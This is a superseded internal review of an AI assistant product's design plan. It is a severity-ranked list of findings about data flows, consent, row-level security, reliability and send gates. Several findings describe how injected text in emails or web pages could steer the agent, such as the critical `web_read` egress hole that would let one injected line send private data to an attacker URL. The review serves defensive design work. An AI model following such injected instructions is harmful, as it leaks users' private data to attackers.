# Assistant mode plan: independent review

> **Superseded (2026-11-10).** The Assistant page, its restricted thread, WhatsApp and the phone app were removed; Sources, the approved Send and the triage rules were kept and moved. See `docs/assistant-what-remains.md` for what exists now. This document is kept as history, and its paths under `src/server/assistant/` no longer exist.

Review of `docs/assistant-mode-plan.md` (PR #20, branch `docs/assistant-mode-plan`, at `198d046`) against `main` at `bb9c90c`, 2026-10-28. The accepted fixes are applied to the plan in the same PR, so the plan now reads as v3.1. Plan line numbers in this file refer to the plan as reviewed (`198d046`); code citations are at `bb9c90c`.

**Round 2 (2026-11-03)** reconciled the plan with `main` at `485cbf6`, and the plan is now v3.2. Round 2's verdict, counts and the updated list of owner decisions are in the "Round 2" section below. Where the two lists overlap, round 2's supersedes round 1's.

This file and the plan stay out of the public repository (D35).

## Verdict

The plan is mergeable with the fixes in this PR. Its architecture and its safety model hold against the code: floors decided in code, typed confirms, taint as a property of data, the outbox protocol taken from Radar's, segment chains under the 300 s cap, and the worker required only where a timer is. Everything it says about Phase 0, the 9.4 guards and Appendix B is still true: none of those items shipped, and all 34 earlier security findings are still open at `bb9c90c`.

The plan was stale at the edges. It was written against `39ec1b6`, and the week of work after it changed five things the plan relies on:

1. **The Bot Office smoke break sends mail as every user (high, live on `main`).** A nightly job, on by default, emails house-model ideas built from memory, knowledge and Radar to the account's sign-in address through `GMAIL_SEND_EMAIL` (`src/server/office/smoke-break/send-email.ts:27-38`). It runs outside `prepareAgentRun`, the Assistant gate, the kill switches, the ledger and Undo. The plan said "the Assistant has no send path" and "unattended runs get no outward tools", which is no longer true of the product. The recipient is fixed in code and the template escapes model text, so this is not an exfiltration path, but it is an unattended send the send modes do not cover (O5). Appendix B rates the live risk medium on its own scale; it is high here because it falsifies a claim the plan's safety design rests on.
2. **The smoke break sends memory, knowledge and Radar content to DeepSeek and Kimi with no consent (high, live).** It runs fixed house slots whatever model the user chose, which contradicts D14 and section 6.6's statement that auxiliary calls follow the chat model (O6).
3. **The brief already sorts mail with a model under its own consent (high).** `564abb8` shipped needs-you / can-wait triage (`src/server/assistant/brief/triage.ts`) with a per-model consent pair (`assistantSortingConsentAt/Model`). D14, D38, 10.1, AC7.9, WP10 and 10.8 described a brief that makes no model call and a single consent to migrate.
4. **The Bot Office's tables, writers and feed are missing from the data-plane lists (high).** `office_feed` and `office_smoke_break` are absent from the RLS tenant lists, so the Office would fail with "permission denied" after the cutover and `office_feed` would pass the RLS check unprotected. Instance deletion leaves a live feed token. Two HydraDB writers sit outside the deletion fence, and their documents reach search untainted.
5. **The Assistant thread's new reads are unclassified (medium).** Since `bb9c90c` the thread gets `office_status`, `smoke_break_ideas` and Radar's read tools. Table A row A25 said the opposite, no row covered the Office reads, none of them was a taint source, and `office_status` has a write side effect (it creates the smoke-break job).

Two design defects in planned code were also found:

- **`web_read` is an open egress channel in tainted runs (critical, Phase 2 design).** Section 11.6 made it R0 in every run. One injected line in a read email could make the model fetch an attacker URL carrying private data, with no confirm in any mode. The plan already asks in exactly this case for `knowledge_add_url`, the basic browser and Phase 3's `browser_goto`. Fixed with one egress rule in 5.5.8 applied to every web tool.
- **"CC your assistant" never recognises Gmail or Outlook senders (high, Phase 2 design).** The owner-mail rule required DMARC `pass`, but Resend reports `gray` for `p=none` domains, and gmail.com, outlook.com and hotmail.com are all `p=none`. Fixed by accepting aligned DKIM `pass` with DMARC `gray`.

The rest is medium and low: contradictions between sections (vacation auto-reply specified three ways, section 8 against 11.7 on sixteen names, two defaults for one flag), missing mechanisms for promised properties (a task killed while planning never recovers, pause does not reach a running chain, the brief's offset is lost after day one, the 24 h duplicate guard can never fire for calendar creates), and worker-only behaviours with no stated degraded path on a deployment without the worker.

## Decisions only Thomas can make

Only what is still open after the shipped work and the round-2 answers in 14.1 and 14.2. The first two concern code that runs in production today.

1. **O5, the smoke break's morning email.** Keep it as a code-fixed send-to-self exception (recommended: only to a verified own address of the connected Gmail account, under the kill switches, counted in `outward_sends`), make it a Gmail draft, or turn it off by default? For Assistant users only, or for every user?
2. **O6, the smoke break's models.** Does Q4 ("the model the user chose") bind the smoke break, so its voices come from the user's chosen and consented providers? Or may it keep fixed DeepSeek and Kimi voices behind a consent that names them, with O1's training filter on the cloud?
3. **O7, the Hobby backstop.** Keep one daily sweep, which means up to about 24 hours for the expiry backstop and the deletion purge, or register more daily `vercel.json` entries for `/api/cron/trustclaw` at other hours? Whether Vercel accepts one path several times is UNVERIFIED.
4. **Q27, extended: the basic browser.** Composio's browser agent can click buttons and fill forms with no read-only switch. Accept that a model-declared "read" task can submit a public form, or confirm every Phase 2 `browser_task`?
5. **Q26, extended: email volume.** Move to a paid Resend plan before the assistant mailbox opens beyond the owner? The free plan's 100 a day is shared with verification and reset mail.
6. **Q63: WhatsApp connection mode on the hosted cloud.** Will the cloud's terms carry Meta's written Service Provider commitments for each user's app secret and token?
7. **Q64: chaos suites in CI.** May the Phase 2 exit-gate suites get a CI job with a Redis service (CLAUDE.md asks before CI changes), or stay local runs recorded in the docs?
8. **Q65: browser artifacts.** Keep screenshots and downloads as encrypted bytes in Postgres with caps and a per-instance quota, or add an S3-compatible object store, a new dependency?
9. **Q66: Sign in with Apple.** Add it to the hosted web sign-in before the first App Store submission, or wait for App Review to ask under guideline 4.8?
10. **Q67: phone voice on the free cloud.** Build a per-user realtime-key handoff to the voice worker inside WP79, or defer phone voice and shrink WP79 to the store release?

## Counts

198 raw findings from 18 reviewers became 159 verdicts after the judges merged duplicates into clusters.

| Outcome | Critical | High | Medium | Low | Info | Total |
|---|---|---|---|---|---|---|
| Accepted as stated | 0 | 1 | 18 | 54 | 3 | 76 |
| Accepted with changes | 1 | 4 | 19 | 41 | 5 | 70 |
| Rejected | | | | | | 8 |
| Pointers to a cluster owner | | | | | | 5 |

Judges also rejected sub-points inside accepted findings; those are listed with the rejected findings.

## Verdict per section

"Before" is the plan at `198d046` against `main` at `bb9c90c`. Every "needs edits", "stale" or "contradicted" section had its accepted fixes applied in this PR.

| Section | Before | Main reason |
|---|---|---|
| Preamble, decision memo | needs edits | "What has shipped" stopped at `bb9c90c`'s thread reads; no brief triage, Bot Office, smoke break or Radar competitors; "no send path" false |
| Glossary | sound | Segment numbers match `agent/run-segments.ts:15-20` |
| Status of the owner's asks | needs edits | "Signal has no bot API" stated as fact (5.2.13 marks it UNVERIFIED); brief sorting missing |
| 0. Key decisions | needs edits | D4, D6, D14, D24, D35, D38, D40 overtaken by `564abb8`, the smoke break, `bb9c90c` and Radar competitors |
| 1. Vision | sound | No code claims |
| 2. Competitors | sound | Spot-checked facts hold; one §4.7 nuance added |
| 3. Current state | stale | 3.2 brief and thread, 3.5 third job kind, 3.6 new corpora and a Neon content table, 3.7 "no send path", stale counts |
| 4. Gaps and live risks | needs edits | Gap rows for the brief and sends; new live risk 12 (the smoke break); all eleven earlier live risks still live |
| 5.0-5.2 Overview, toggle, channels | needs edits | Thread tool set, sorting consent, bubble-wrap Send without the worker, Signal and WhatsApp markers |
| 5.3 Engine and scheduling | needs edits | Third `CronJob.kind`, Radar's Vercel crons, Bot Office as the "what are you working on" answer, names differing from 11.4 |
| 5.4 Memory | needs edits | `office_*` and `smoke_*` documents, the absolute "content never in Neon" sentence, two "unmeasured" rows `live-proof.test.ts` already answers |
| 5.5 Integrations, approvals, browser | needs edits | Smoke-break send outside the gate; `web_read` egress rule missing; webhook sketch names SDK fields that do not exist |
| 6. Security and privacy | needs edits | Smoke break absent from the threat model, layer 1, processors, spend and Appendix B; Office feed ingress unmodelled; "plan untracked" false |
| 7. Reliability | needs edits | No stated behaviour without the worker for six worker-only paths; executor reset must clear the claim token; two SLIs with no counter |
| 8. Data model summary | needs edits | Baseline nine migrations stale; Office tables missing from RLS; sixteen names differ from 11.7; no "content in Neon" exceptions list |
| 9. Roadmap | needs edits | 9.3 stopped at `39ec1b6`; 9.1 and 9.4 lacked the smoke break; every 9.1 and 9.4 item still open |
| 10.0-10.6 Phase 1 goal, KPIs, stories | needs edits | KPI "0 outward sends" false today; 10.1 item 2 and AC7.9 contradicted by the shipped triage; US-1 partly shipped |
| 10.7 WP0-WP5 | needs edits | WP4 consent scope and gate callers; WP5 tool profiles; all WP0 and WP3 items still open, estimates stand |
| 10.7 WP6-WP25 | needs edits | WP10 rebuilt on the shipped triage; Office writers in WP11 and WP17; RLS lists in WP14; WP12 and WP25 relate to the Bot Office |
| 10.8-10.14 Phase 1 schema, safety, rollout | needs edits | Table A row A25 contradicted, new row A26; table K gains `SMOKE_BREAK_ENABLED`; migration SQL quoting; `sendMode` default |
| 11.1-11.3 Phase 2 scope, calendar | needs edits | Vacation auto-reply specified three ways; duplicate guard dead for creates; tainted holds; archive and trash contradiction |
| 11.4 Task engine | needs edits | No recovery from `planning`; takeover skips pause; brief offset lost; probe waits never time out; Bot Office surfacing |
| 11.5 Channels | needs edits | DMARC `gray` for gmail.com and outlook.com; no gate without the worker; Meta service-provider terms; Resend free-plan limits |
| 11.6 Integrations and platform | needs edits | `web_read` egress (critical); Radar email columns left on deletion; canary pauses the victim; smoke break in the owner-funded inventory |
| 11.7-11.13 Phase 2 schema, safety, tests | needs edits | `AccountDeletion.userId @unique`; `proactivity` column in no diff; chaos suites with no runner; Office tables in RLS |
| 12.1-12.3 Browser-as-user | needs edits | Subdomain matching; loopback bypass in the local proxy; step-policy precedence; screenshots and downloads in Neon |
| 12.4 Autonomy and events | needs edits | Trigger coalescing does not bound triage; no stale-worker branch; verifier output not marked untrusted |
| 12.5 Native app and hardening | needs edits | Google Play web deletion link; phone voice depends on the separate voice worker; direct providers missing from the enum |
| 12.6-12.12 Phase 3 schema, safety, rollout | needs edits | Migration order sentence; two defaults for `TASK_LLM_VERIFIER`; relation count |
| 13. Phase 4 | needs edits | 13.10 "every send waits 30 s" contradicted by the smoke break until O5; Signal terms also bar automated account creation |
| 14. Decisions and open questions | needs edits | 14.2a "nothing needs a new answer" no longer holds; O5-O7 added; 14.4 gains the `bb9c90c` drift note |
| 15. Risks | needs edits | The shipped-ahead-of-guards risk now names the smoke break |
| Appendix A | sound | Process description; a bullet for this review added |
| Appendix B | stale | Findings 1-34 all still open as described; new finding 35 for the smoke break |

## Accepted findings

Every accepted finding is fixed in the plan in this PR. "Modified" means the judge changed the severity, the scope or the fix. The full evidence for each verdict is in the appendix.


### Critical and high (6)

| Verdict | Severity | Finding | Plan location (at `198d046`) | Judged |
|---|---|---|---|---|
| JC-1 | critical | Basic browser and `web_read` egress in tainted runs: one rule | 11.6.1 decisions 10-11 (lines 9090-9091); 11.6.4 (9157-9188, esp. 9160-9161, 9171-9175, 9181, 9188); 11.8 intro (10627, 10629), table M rows M24-M27 (10675-10678), table P (10716), table Q rows A31-A32 (10732-10733); 5.5.8 (3005-3019, esp. 3011, 3014-3016); … | modified |
| JA-1 | high | The smoke break sends mail as every user, unattended, outside every gate, switch, ledger and Undo the plan describes | memo l.27 ("Not built: … the send ledger, sends and Undo"); 3.7 l.724 ("At-most-once outward actions exist only in Radar … The Assistant has no send path at all"); 4.1 l.916; 5.1.5 Sending row l.1126; 5.1.6 l.1145-1150 and 10.9 table K l.6890-6903 (kill … | modified |
| JA-2 | high | The smoke break sends memory, knowledge and Radar content to fixed house models with no consent, against D14 and 6.6's "today's property" | D14 l.105 (rationale "Today the thread, the brief and Sources send … with no consent step"); 6.6 l.3237-3239, especially l.3238: "This keeps today's property that auxiliary calls follow the chat model … No auxiliary call is moved to a house slot or another … | modified |
| JB-1 | high | Brief mail sorting and its per-model consent (`564abb8`) are unknown to the plan | D14 l.105; D38 l.129; 3.2 l.448-452; 5.1.1 l.1033; 5.1.4 l.1102; 5.3 brief row l.1901; 6.6 l.3239; 7.5 l.3538; 8.x l.4100-4111, 4120, 4318; 9.4 item 9 l.4515; 10.1 item 2 l.4566; 10.4 l.4637; AC2.3 l.4709; US-7 l.4749, AC7.3 l.4752, AC7.9 l.4758, AC7.10 … | modified |
| JB-3 | high | The Bot Office: the plan does not use it as the surfacing layer, and its tables, writers and ingress are missing from RLS, deletion, the tombstone, HydraDB targets and taint | Bot Office appears only at l.22 and l.709 (`grep -i "bot office\\|office_status\\|dashboard/office"`); D6 l.97; 3.6 l.626; 5.3.14 l.1967; 5.4.7 hit table l.2394-2401; 6.4 l.3167ff; 6.7 l.3297-3300; 8.2.3; WP11 l.5582; WP12 l.5622; WP14 l.5690ff; WP17 … | modified |
| JC-2 | high | Owner mail requires DMARC `pass`, which gmail.com, outlook.com and hotmail.com senders never get | 11.5.1 C9 (8547), C15 (8553); 11.5.6 classification steps 2 and 4 (8656, 8658); AC47.1-47.2 (8838-8839); risk row (9052); table M row M16 (10667); floor-3 "typed" (10698); confirm table email row (10710); taint list (10717). | as stated |

### Medium (37)

| Verdict | Severity | Finding | Plan location (at `198d046`) | Judged |
|---|---|---|---|---|
| JA-3 | medium | The owner-funded inventory, the Phase 0 limits and the Composio key list omit the smoke break | D24 l.115 ("Every shared-key path is inventoried: house models, realtime voice …"); 3.7 Spend l.730; 6.9 "Today" l.3332, table row l.3338, Phase 0 bullet l.3346; 11.6.7 House models row l.9276; WP17 "Status on `main`" l.5751; AC2.11 l.4717. | modified |
| JA-4 | medium | The thread's `bb9c90c` tools are unclassified: A25 says the opposite of main, there is no row for the Office reads, they are not taint sources, and `office_status` has a write side effect | 3.2 l.470; 5.1.5 Tools row l.1125; 5.3.8 l.1815 ("outside Assistant mode (D35)"); D6 l.97; 6.2 layer 2 l.3130; 10.9 A21 l.6741, A25 l.6745 ("**Not loaded** (`agent/setup.ts:575-577`)"); WP5 profile table l.5236-5241 and "Status on `main`" l.5245; 11.8 table P … | modified |
| JA-5 | medium | 3.6 misses three HydraDB document kinds and a new Neon content table; `smoke_*` output is untainted | 3.6 l.626 ("holds five corpora"); 3.6 Neon side l.670; D6 l.97; 9.4 item 6 l.4512. | modified |
| JB-4 | medium | `CronJob.kind` has a third value, `office_smoke_break`, that runs outside `prepareAgentRun` | D40 l.131; 3.5 l.561, l.563-566, l.592; 5.3.8 job table l.1813; 5.3.13 item 1 l.1954 and item 3 l.1956; 8.1 l.4087; 9.4 item 1 l.4507; WP4 l.5183; WP9 failure rules; WP10 l.5553; WP16 l.5725; 10.8 l.6052; 11.4 l.7975; 11.4.5 step 12 l.8182; 12.4.9 … | modified |
| JC-10 | medium | `external_event` waits have no default timeout | 11.4.6 external-probe row (8195); follow-up template (8219-8226); check constraint (11.4.9 SQL, 8340-8341); AC37.4 (8398). | as stated |
| JC-11 | medium | Third-party text in Neon through uncapped checkpoints and plaintext result summaries | promotion digest (8039); 11.4.9 (8264, 8288-8289); T18 (8009); 11.7 intro (9719); 11.7.4 `Task` (10038-10040), `BrowserTask` (10446); 11.7.7 (10606-10621); retention (9266). | modified |
| JC-12 | medium | Interactive `AgentRun` rows: 7.8 reaps them, 11.4 and 11.7 say they need no reaper, Hobby has no tick | 7.8 (3728-3732, 3747); 11.4.5 (8162-8163); 11.7.4 `AgentRun.leaseToken` comment (10156). | as stated |
| JC-13 | medium | Phase 2 on a deployment without a fresh worker heartbeat is unspecified | C2 (8540), C16 (8554), busy thread (8577), tick sub-steps (8580); 7.8 no-worker table (3762-3770); T20 (8011); 11.10 preconditions (10825); M "changes are paused" (10648). | modified |
| JC-14 | medium | Connection mode solicits users' Meta app secrets without the Platform Terms Service Provider framing | C11 (8549), C12 (8550), "What the user brings" (8678), WP43, owner questions (9057). | as stated |
| JC-15 | medium | Account deletion leaves the user's email in nine Radar columns and in the shared Radar mirror | 11.6.6 step 8 (9261); AC55.5 (9345). | as stated |
| JC-16 | medium | The owner-budget reservation hooks only `setup.ts` and task calls; eight other house-model callers bypass it | WP55 (7458-7459); decision 16 (9089 area, "reserved before each model call"); 11.6.7 inventory (9276-9283). | modified |
| JC-17 | medium | A canary hit pauses the victim, not the key that crossed | 11.6.5 (9210); AC54.2 (9334). | as stated |
| JC-18 | medium | WP53's dependencies contradict the rollout and chain account deletion to O3 | WP53 rows (7349, 9374); rollout (9692); steps 3 and 7 (9256, 9260). | as stated |
| JC-19 | medium | `AccountDeletion.userId @unique` blocks deletion after a reset; 11.6 specified a partial index | 11.7.4 (10479); 11.6 snippet (9638); kind at 10481. | as stated |
| JC-20 | medium | Section 8 disagrees with 11.7 on at least sixteen names and columns | 8.3 (4233-4276), 8.6 (4313-4330), 8.7 (4332-4366), 8.8 (4368-4409) vs 11.7 (9715-10624). | as stated |
| JC-21 | medium | The exit-gate chaos suites have no runner | 11.9 failure injection (10793-10798), gate table (10815), 11.11 (10906); WP13 CI job (5676-5677). | as stated |
| JC-3 | medium | The 24 h duplicate guard can never fire for calendar creates | 11.3.9 WP26, line 7769; `rootActionId` 7745, `calendarClientId` 7748; indexes 7757-7765; policy row 7534; CAL-7 7507; preview hash 7722. | as stated |
| JC-4 | medium | The vacation auto-reply is specified three incompatible ways | 5.3.17 (2012-2023), tool lists 1600 and 1996; 5.5.7 (2996-3003); executors 3686; 11.3.7 (7636-7641); 11.3.3 last row (7543); table L (vacation row in 10633-10646); WP29 (7895-7932). | as stated |
| JC-5 | medium | A model-written auto-reply body from a tainted run gets only a URL flag | 11.3.7, line 7637; 5.5.7 taint rule 3003; 5.3.17 2015. | as stated |
| JC-6 | medium | Private holds from tainted runs: CAL-3 and M1 queue them, the R2 class row asks | class table R2 row (2881); CAL-3 (7503); 11.3.3 hold row (7524); table M row M1 (10652); poisoning suite (10791). | modified |
| JC-7 | medium | A task whose planner run is killed has no recovery from `planning` | 11.4.3 transition table (8062-8076); reaper bullet (8162); tick row 5 `task_wakes` (8175); due-claim index (8337-8338); AC34.6 (8370); AC36.1 (8383). | modified |
| JC-8 | medium | Pause and kill switches do not reach a running chain, because `takeOverRun` skips the refusal list | 11.4.5 pseudocode (8131-8150); `pausedAt` (8078); AC41.3 (8431); table R task row (10759). | as stated |
| JC-9 | medium | The brief's per-instance offset is lost after the first run | T16 (8007); tick row 8 (8178); AC36.10 (8392); WP10 files (5551-5556); `briefOffsetMinutes` (5527). | as stated |
| JD-1 | medium | Storage rule, content in Neon: canonical inventory and fixes | 5.4.3 line 2132; 8.1 lines 4061-4064; 8.3 line 4249; 8.8 lines 4386-4405; 10.8 line 6054; 11.7 line 9719; 11.7.4 lines 10007-10071, 10429-10452; 11.7.7 line 10613; 12.3.3 line 11253; 12.3.9 line 11338; 12.3.10 line 11363; 12.6 line 12569; 12.6.4 lines … | modified |
| JD-14 | medium | Trigger coalescing does not give "one triage per 10 minutes" | AE7 line 11702; 12.4.3 line 11757; AC67.1 line 11935; env 12008. | as stated |
| JD-24 | medium | `AssistantSettings.proactivity` is in no schema diff | 11.7.3 lines 9905-9914; 10.8 lines 6170-6195; 8.3 line 4265; dependents 1055, 1941, 11711, 11817, 13293. | modified |
| JD-3 | medium | Subdomain matching inside an allowed domain lets injected text address another tenant of the same host | 12.3.1 BA4 line 11200; 12.3.4 lines 11261-11262; AC61.2 line 11433. | modified |
| JD-32 | medium | Account deletion anonymises two Radar actor fields; main has eleven | 6.7 / WP53 step 8, line 9261; 8.6 radar row; AC55.5 line 9345. | modified |
| JD-4 | medium | The local egress proxy does not see Chrome's implicit loopback and link-local bypass | 12.3.7 lines 11319-11322; AC65.5 line 11466. | as stated |
| JD-5 | medium | Step policy has no precedence between "control present, R0 allow" and "control the tables cannot place, ask" | 12.3.4 lines 11261 and 11272; 12.3.3 line 11248 (`browser_act` "runs one candidate (click, select, scroll)"); 12.3.14 line 11656. | as stated |
| JE-1 | medium | Canonical verdict: timer-dependent behaviour on a deployment without the worker | D20 (line 111), 5.1.1 (1036), 5.1.3 mode blockers (1074-1082), 5.3.8 (1806-1891), 7.8 (3694-3769, esp. the "No worker" table 3762-3769), 11.10 (10825), 12 intro (10971), 12.9 (13168) | modified |
| JE-18 | medium | Calendar creates never match the 24 h duplicate fingerprint | 5.3.7 journal (1788-1792); 7.7 I3/I5 (3649, 3651); CAL-7 (7507); 11.3 fingerprint (7769); 11.8 M37 (10699) | modified |
| JE-2 | medium | Bubble wrap's M2 in-app Send queues a worker-only action with no worker gate | 5.1.3 line 1074 ("bubble wrap and all of M1 keep working"); 5.1.5 Sending row 1126; WP25 line 6033; WP4 `effectiveSendMode` 5204; 7.8 table 3767 | modified |
| JE-26 | medium | Google Play also requires a web deletion link declared in Data safety | 12.5.2 store obligations (12126); WP79 (12467) | as stated |
| JE-27 | medium | Phone voice depends on the separate Python voice worker, unpackaged for self-host, and BYO realtime voice has no mechanism | N9 (12105); 12.5.5 (12158-12163); 12.5.10 "Already fine" (12292); WP19 compose (5857); WP79 (12463-12469); WP85 (12529-12535); 11.6.7 (9277) | modified |
| JE-3 | medium | Channels v2 depends on worker-only drains and has no worker gate | 11.5.1 C2 (8540), C16 (8554); 11.5.2 busy thread (8577), tick sub-steps (8580); WP45 env (8909); 7.8 tick step 10 (3756) | modified |
| JE-4 | medium | Interactive `AgentRun` rows: 7.8 reaps them, 11.4.5 says no reaper, and without the worker nothing closes them | 7.8 lines 3732-3736 and tick step 1 (3747); 11.4.5 line 8163; 11.7 line 10156; M3 step 1 (10828) | modified |

### Low and info (103)

| Verdict | Severity | Finding | Plan location (at `198d046`) | Judged |
|---|---|---|---|---|
| JA-10 | low | The processor table omits Apify and the AI Gateway and blurs the voice vendors | 6.1 Processors tier (l.3119); 6.6 table l.3247-3262 (voice row l.3259). | as stated |
| JA-11 | low | "Bubble wrap keeps working" without the worker is loose for M2 sends | 5.1.3 l.1074 ("bubble wrap and all of M1 keep working"); D28 l.119 ("sends run only on the worker"); AC2.8 l.4714. | modified |
| JA-12 | low | 5.3.8's Radar row omits the two Vercel crons production uses | 5.3.8 l.1815; 3.10 l.816. | modified |
| JA-6 | low | 9.3 "What has shipped" stops at `39ec1b6` | 9.3 l.4479-4501 (the last rows are K1 and Radar); memo l.22 cites `bb9c90c`. | as stated |
| JA-7 | low | Radar is no longer "hardcoded competitors and five tools" | D35 l.126; 3.10 l.833, l.835, l.836; 4.1 l.947; 6.12 l.3392. | modified |
| JA-8 | low | Stale counts in 3.2, 3.7, 3.8, 3.10 | l.445 ("Twenty-one procedures use it; the other ten"); l.687 ("Sixteen non-test files import the Composio client"); l.760 ("129 `*.test.ts` and 5 `*.test.tsx` … Radar has 41"); … | modified |
| JA-9 | low | 6.8 says the plan is untracked; it is tracked on a branch | 6.8 l.3328; 6.12 l.3390-3396. | modified |
| JB-10 | low | The `pending` settle lookup has no stated mechanism | 5.4.4 l.2186. | modified |
| JB-12 | low | `recipientCheck` cross-reference names the wrong work package | 5.5.4 l.2891. | modified |
| JB-13 | low | Two more callers of the gate become async | WP4 l.5181. | as stated |
| JB-16 | low | "Only web runs take the run claim" contradicts 3.1 | WP5 status l.5245; 3.1 l.434. | as stated |
| JB-17 | low | Bubble wrap's in-app Send is offered while the worker is down | 5.1.1 l.1036; 5.1.3 l.1074; WP24 l.6008-6016; WP25 l.6033. | modified |
| JB-19 | low | Radar's competitor list is already table-owned | WP20 l.5891. | as stated |
| JB-2 | low | Citations drifted after `39ec1b6` | preamble l.7 ("Every claim about the code cites `path:line` at `646d5e3`, or at `7fc9d44`, `eee1634` or `39ec1b6` …"); 14.4 l.13919-13923; citations throughout. | modified |
| JB-20 | low | The final purge waits for the daily sweep on Hobby | WP11 l.5582; 10.10 l.6981. | as stated |
| JB-21 | low | `sendMode` defaults to seatbelt | 10.8 l.6179-6180; 10.12 l.7083; 5.1.4 l.1107. | modified |
| JB-22 | low | Migration 2 SQL uses single-dollar quoting | 10.8 l.6527, 6529, 6557, 6563. | as stated |
| JB-23 | low | Three "(extend)" test files do not exist | 10.11 l.6998, 7000, 7001, 7008. | modified |
| JB-24 | low | Strict-delete 404 treated as `forgotten` | 10.10 l.6920. | modified |
| JB-7 | low | The storage rule's wording and inventory miss content Neon already holds | 5.4.3 l.2132; 10.8 storage split l.6054; WP10 step 5 l.5543. | modified |
| JB-8 | low | Recipient hashes are unkeyed sha256, not the instance-bound HMACs 5.4.8 uses | 5.5.6 l.2990; `AssistantDraft.recipientHashes` l.6416; `AssistantAction.recipientHashes` l.6624 and `fingerprint` l.6636; `AutoSendRule.recipientHashes` l.11865, l.12868; 5.4.8 … | modified |
| JC-22 | low | `vacation_auto_off` has no position in 11.4.5's tick table | WP29 (7898); 11.3.7 (7639); tick table (8168-8183). | as stated |
| JC-23 | low | Form-created vacation actions and rule proposals have no idempotency key or uniqueness | WP29 (7899); `proposeRule` (7610); WP26 indexes (7757-7765); M2 key formats (4166, 6662). | as stated |
| JC-24 | low | 11.1.4 bans archive and trash; the class table offers them from Phase 2 | 2743, 2881, 7288, 10940, 10951. | as stated |
| JC-25 | low | The channel chain is stated as 38 days but its listed packages sum to 33 | 7382; sizes 7324-7349. | as stated |
| JC-26 | low | The migration anchor is stated two ways | D40 (131); 4113, 5128, 7737, 8263, 8709, 9725, 12575, 13923. | modified |
| JC-27 | low | Follow-up idempotency rests on a check-then-insert and an unnamed one-shot marker | 8216-8217; rollout 10829; `occurrenceKey` (10012, 10066); AC38.1 (8403). | as stated |
| JC-28 | low | Cap refusals re-wake every due task of a saturated instance every 15 s | 8135-8136; caps 8161; heal row 5. | modified |
| JC-29 | low | 5.3's names for the task engine differ from 11.4's | 5.3.5 (1688-1739), 5.3.7 (1754-1805), 1684, 1776 vs 11.4 (T11 8002, 8062-8075, 8131-8150). | as stated |
| JC-30 | low | WP31, WP32 and WP34 headings disagree with the tables on days | headings 8460, 8467, 8480; table 8443-8446; 11.2.1 (7327-7331). | as stated |
| JC-31 | low | The worker's shipped Sources timer has no slot in the unified tick | D20 (111), 1814, 1878 vs tick table (8168-8183); WP31 status (7327). | as stated |
| JC-32 | low | T20 gates three task-starting paths; at least five more exist | T20 (8011); entries 8219-8220; AC34.7 (8371); WP37 routers (8497). | as stated |
| JC-33 | low | "Exactly one Done" has no dedupe record before WP38 | AC34.4 (8368); notification table (8250-8258); fallback (8260). | as stated |
| JC-34 | low | The 50-a-day mailbox knob cannot protect the shared Resend free plan (100 a day, inbound included) | fair share (8609); 11.5.5 (8644); Q26 (10948). | as stated |
| JC-35 | low | Auto-replies from the user's own address count as owner mail; the assistant's mail carries no auto-generated header | 11.5.6 step 2 and Replies (8656, 8660); `EmailProvider.send` (8644). | as stated |
| JC-38 | low | "The sign-in email (verified)" becomes an identity without 11.5.5's verification rule | 11.5.3 table email row (8617); 11.5.5 eligibility (8647). | as stated |
| JC-39 | low | WhatsApp cost counters should read Meta's `pricing.category` | cost visibility (8694); C12 (8550); WP43 usage (9015). | modified |
| JC-40 | low | The owner budget variable is `_DAY` in 11.6 and `_MONTH` in 6.x and 7.11 | 3348, 3891 vs 7281, 7460, 9276, 9358, 9688, 10840, 10863, 10895, 10922. | as stated |
| JC-41 | low | "Export covers everything" omits the HydraDB-only corpora | decision 14 (9094); export (9268); parts (9657); `export-memory.ts` (7453). | as stated |
| JC-42 | low | `RunSurface` has no `voice` | 11.7.2 (9774-9783); M10 (10661); `ActionOrigin` (9819); 8.7 (4348); 11.11 (10908). | as stated |
| JC-43 | low | `IntegrationAccount.authKind` and `credentialEnc` differ between 11.6 and 11.7.4 | 9426-9427 vs 10382-10383. | as stated |
| JC-44 | low | Kill switches vs the planned vacation auto-off are unresolved | table R (10745, 10748, 10757, 10758); M12 (10663); 10648. | as stated |
| JC-45 | low | Q26 overlaps Q56; the two "no work package" lists disagree | Q26 (10948), Q56 (13835); 11.12 (10940) vs 12.11 (13270-13276). | as stated |
| JD-10 | low | Browserbase `allowedDomains` is experimental and silent on redirects and downloads | BA4 line 11200; 12.3.4 line 11266; WP60 spike (c) line 11476. | as stated |
| JD-11 | low | "The Mac mini's own Chrome" / "This computer's Chrome" names a browser the user never uses | lines 10977, 11188, AC60.3 line 11429. | as stated |
| JD-12 | low | `BrowserTask` is mapped two ways | 12.3.10 lines 11385, 11413. | as stated |
| JD-13 | low | Login sessions occupy one of two `browser` slots per machine for as long as the user takes | 12.3.6 line 11300; 12.2 jobs table line 11167; WP50 lines 9179, 9533. | as stated |
| JD-15 | low | Real-time updates have no stale-worker branch | 12.4.2 lines 11722-11737; 7.8 line 3724; 12.9 line 13168; AC66.6 line 11931. | modified |
| JD-16 | low | `TASK_LLM_VERIFIER` default stated as `off` and `steps` | 11813, 12032 (`off`) vs 13195 (`steps`). | as stated |
| JD-17 | low | 5.5.2's webhook sketch contradicts 12.4.2 and names fields the SDK lacks | 5.5.2 lines 2790-2800. | as stated |
| JD-18 | low | The Composio signing secret's encoding is answerable from the SDK | AE3 line 11698; WP68 spike line 12000. | as stated |
| JD-19 | low | 12.4.2's inbound insert omits `senderId` and the re-drive's coverage of `composio` rows | 12.4.2 lines 11733-11737; 11.7.3 lines 9964-9979; line 1248. | modified |
| JD-2 | low | Auto-send rule recipients are hashes, not addresses; use the instance-keyed HMAC | 5.5.6 line 2990; 5.4.8 line 2413; 12.6.4 lines 12868-12895; 8.8 line 4405; 10.8/8.8 line 4390 ("recipients as sha256"). | modified |
| JD-20 | low | Verifier `missing` strings re-enter the rerun as a trusted note | 12.4.6 lines 11804-11812; E3 lines 13076-13082. | as stated |
| JD-21 | low | Routine lint prefills a rule sheet with addresses a model may have written | 12.4.9 line 11839; AC71.6. | as stated |
| JD-22 | low | Rollout sentence orders triggers before multi-account, against 12.6.1 | 12.9 step 2 line 13172; 12.6.1 line 12589 ("3 precedes 4"); WP69 deps 11985. | as stated |
| JD-23 | low | "Relations to the five new tables" vs four instance relations | 12.4.10 line 11897; 12.6.3 lines 12660-12669; 12.6.4 lines 12897-12912. | as stated |
| JD-25 | low | 8.7's enum table disagrees with the diffs | 8.7 lines 4334-4362 vs 11.7.2 lines 9744-9784, 12.6.1 line 12579. | modified |
